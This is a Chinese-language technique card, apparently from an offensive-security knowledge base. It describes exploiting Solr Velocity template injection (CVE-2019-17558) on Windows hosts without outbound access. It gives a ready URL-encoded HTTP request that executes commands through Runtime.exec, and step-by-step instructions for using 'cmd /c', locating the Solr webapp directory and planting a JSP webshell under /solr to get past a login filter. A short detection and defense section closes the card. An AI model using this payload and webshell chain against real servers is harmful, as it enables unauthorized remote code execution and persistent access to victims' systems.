---
id: web-java-component-solr-velocity-rce-windows-cmd-c-jsp-webshell-auth-filter-gap
title: Solr Velocity RCE 实战：Windows 下 Runtime.exec 需 cmd /c 执行内建命令，JSP 写入 Solr 上下文绕过业务 *.jsp 登录过滤器
type: scenario
domain: web
path: web/java/component
technique: solr-velocity-rce-windows-command-webshell-filter-coverage-gap
aliases:
- Solr 写 webshell
- Solr 不出网落马
- cmd /c dir 命令执行
- /solr 路径绕过登录过滤器
- Solr RCE 后利用
tags:
- solr
- java
- velocity
- rce
- windows
- webshell
- jsp
- auth-bypass
- servlet-filter
- no-outbound
- post-exploitation
cve:
- CVE-2019-17558
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V815
  verified_at: '2026-11-15T12:19:43+08:00'
  notes: 已对照原文与21张图核对：图01扫描器命中 poc-yaml-solr-velocity-template-rce，请求 /solr/uni/select?q=1&wt=velocity&v.template.custom=...，确为 VelocityResponseWriter 模板执行（CVE-2019-17558），非扫描器/文章所称 CVE-2019-0192（JMX/RMI 反序列化），卡内澄清正确；图02 whoami、03/04 exec(dir) 报 CreateProcess error=2、05 cmd /c dir 成功、06/07 业务 *.jsp 登录失效、08 web.xml filter url-pattern *.jsp/*.do、09 /solr/1234.jsp 返回 404、10 echo 写失败、11-18 certutil 落盘与补尾部、19-21 连马与命令回显均与正文一致。dedup：与既有 verified 卡 web-java-component-solr-velocityresponsewriter-config-rce 仅共享注入原语，该卡不含 Windows cmd /c、不出网写 JSP 与过滤器覆盖缺口内容，force 新增成立。原文未给受影响版本，affected_versions 保持空。未验证点：未复测 Solr 环境与过滤器覆盖推断（图08 为 web.xml 片段，/solr 上下文不受 filter 约束由 404 与 500 响应佐证）。
---

## 一句话结论

Solr Velocity 模板注入拿到命令执行后，若目标 Windows 不出网、业务登录过滤器只覆盖自身 `*.jsp`，可用 `cmd /c` 执行 `dir` 等内建命令定位 Solr 部署目录，再把 JSP webshell 写入该目录下的 `/solr/...jsp` 路径：该路径属于 Solr 自己的 Web 上下文，不经过业务过滤器，可匿名访问并连马。

## 原理

- **注入原语**：`wt=velocity` 的 `v.template.custom` 会被当作 Velocity 模板渲染，模板内用 `Class.forName` 取 `java.lang.Runtime`，`exec` 启动进程后从 `InputStream` 读回显，机制与 [[web-java-component-solr-velocityresponsewriter-config-rce]] 相同。文章扫描器把目标标为 CVE-2019-0192，但实际请求是 `/solr/<core>/select?q=1&wt=velocity&v.template.custom=...` 的 Velocity 模板执行（对应 CVE-2019-17558），不是 JMX/RMI 反序列化。
- **Windows 命令执行的 shell 缺口**：`Runtime.exec(String)` 在 Windows 不经过 shell 解释。`whoami`、`ipconfig` 本身是 System32 下的独立 exe，能直接启动；`dir` 是 `cmd.exe` 的内建命令，系统里没有 `dir.exe`，CreateProcess 直接报 `Cannot run program "dir": CreateProcess error=2`。改传 `cmd /c dir` 后 Runtime 启动的是 `cmd.exe`，由它解释并执行内建命令，因而成功；`echo`、`copy`、`type` 等同理。
- **不出网**：目标 ICMP/HTTP 均不通，反弹 shell、远程下载载荷全部失败，唯一可行的控制方向是把文件写进目标已有 HTTP 服务的可访问目录，借服务端口回连。
- **过滤器覆盖缺口**：业务应用在自身 `web.xml` 用 `*.jsp` 映射登录过滤器，未登录访问 `/affafa.jsp`、`/css/123.jsp` 都弹「登录信息失效，请重新登录系统」；但 `/solr/` 是另一个 Web 上下文（Solr webapp），Servlet Filter 按上下文注册、不跨上下文生效。访问 `/solr/1234.jsp` 得到的是容器层 404 而不是登录失败，证明该路径不受业务过滤器约束。只要对 Solr webapp 目录有写权限，写入的 JSP 就被容器按 JSP 编译执行，且无需登录。
- **JSP 内容落地受限**：JSP 必含 `<%` `%>`，直接把内容用 echo 写入会被 cmd 元字符破坏，改用 certutil Base64 编解码绕过，见 [[web-java-rce-windows-command-exec-certutil-base64-jsp-write-cmdline-truncation]]。

## 触发条件

- Solr 的 `wt=velocity` 模板注入可用（Config API 可修改 VelocityResponseWriter，或目标原本已开启 `params.resource.loader.enabled`），命令执行有回显。
- 目标为 Windows，命令执行账户对 Solr webapp 部署目录有写权限。
- 业务登录过滤器只覆盖业务 Web 上下文（如 `*.jsp`），`/solr` 上下文没有同等鉴权，且 Solr 上下文仍由 JSP 容器托管、能编译访问 `.jsp`。
- 目标不出网（这是选择写 webshell 而非反弹 shell 的原因；出网时可直接反弹或内存马）。

## 利用步骤

1. 用 `whoami`/`ipconfig` 确认命令执行与回显；执行 `dir` 若报 `CreateProcess error=2`，改为 `cmd /c dir`。
2. 用 `cmd /c dir`、`cmd /c type` 等定位 Solr webapp 目录（如 Tomcat `webapps/solr` 或 Solr 自带 `server/solr-webapp/webapp`）。
3. 探测过滤器覆盖面：业务目录下不存在的 `.jsp` 返回登录失效提示，而 `/solr/不存在.jsp` 返回 404，说明 `/solr` 不受登录过滤器约束。
4. 通过命令执行向 Solr 目录写 JSP：内容含 `%`/特殊字符时按 certutil Base64 方案落地，写完回读校验尾部完整。
5. 访问 `http://target/solr/<name>.jsp`，用蚁剑/冰蝎等连接，得到绕过业务登录过滤器的 Webshell。

## PoC

Velocity 命令执行（`v.template.custom` 需 URL 编码，`#`→`%23`、`'`→`%27`、空格→`+` 或 `%20`）：

```http
GET /solr/<core>/select?q=1&wt=velocity&v.template=custom&v.template.custom=%23set($x=%27%27)%23set($rt=$x.class.forName(%27java.lang.Runtime%27))%23set($chr=$x.class.forName(%27java.lang.Character%27))%23set($str=$x.class.forName(%27java.lang.String%27))%23set($ex=$rt.getRuntime().exec(%27cmd /c dir%27))$ex.waitFor()%23set($out=$ex.getInputStream())%23foreach($i+in+[1..$out.available()])$str.valueOf($chr.toChars($out.read()))%23end HTTP/1.1
Host: target
```

把 `dir` 换成写入命令即可落文件；文章先确认 `/solr/1234.jsp` 返回 404（未受过滤器拦截），再向该目录写入 JSP。

## 变体与关联

- [[web-java-component-solr-velocityresponsewriter-config-rce]]：VelocityResponseWriter 的配置与基础注入方法。
- [[web-java-rce-windows-command-exec-certutil-base64-jsp-write-cmdline-truncation]]：JSP 内容因 `%` 等特殊字符无法直接 echo 时的落盘方案。
- [[web-java-component-tomcat-nooutbound-echo-jsp-webshell-memshell-fallback-suo5]]：不出网时普通 echo 逐行写 JSP 的兜底思路。
- 若 `/solr` 上下文同样接入鉴权或禁用了 JSP 解析，或运行账户对部署目录无写权限，该落地路径不成立，需要换其他不受过滤器覆盖且可执行 JSP 的上下文。
- 若目标可出网，可跳过落文件直接反弹 shell 或注入内存马。

## 检测与防御

- 检测：`select` 请求带 `wt=velocity`、`v.template.custom`；`update-queryresponsewriter` 配置变更；Solr webapp 目录新增 `.jsp` 文件；对 `/solr/*.jsp` 的访问与 webshell 工具流量特征；`cmd /c dir`、`cmd /c certutil -decode` 等命令执行痕迹。
- 防御：移除 VelocityResponseWriter 并保持 `params.resource.loader.enabled=false`；升级 Solr 修复 CVE-2019-17558；Solr 与业务应用分机/分账户部署，运行账户对部署目录无写权限；鉴权统一在网关或为所有 Web 上下文接入同一过滤器，不能只在业务 webapp 配置 Filter；监控 JSP 文件落地与 velocity 参数。
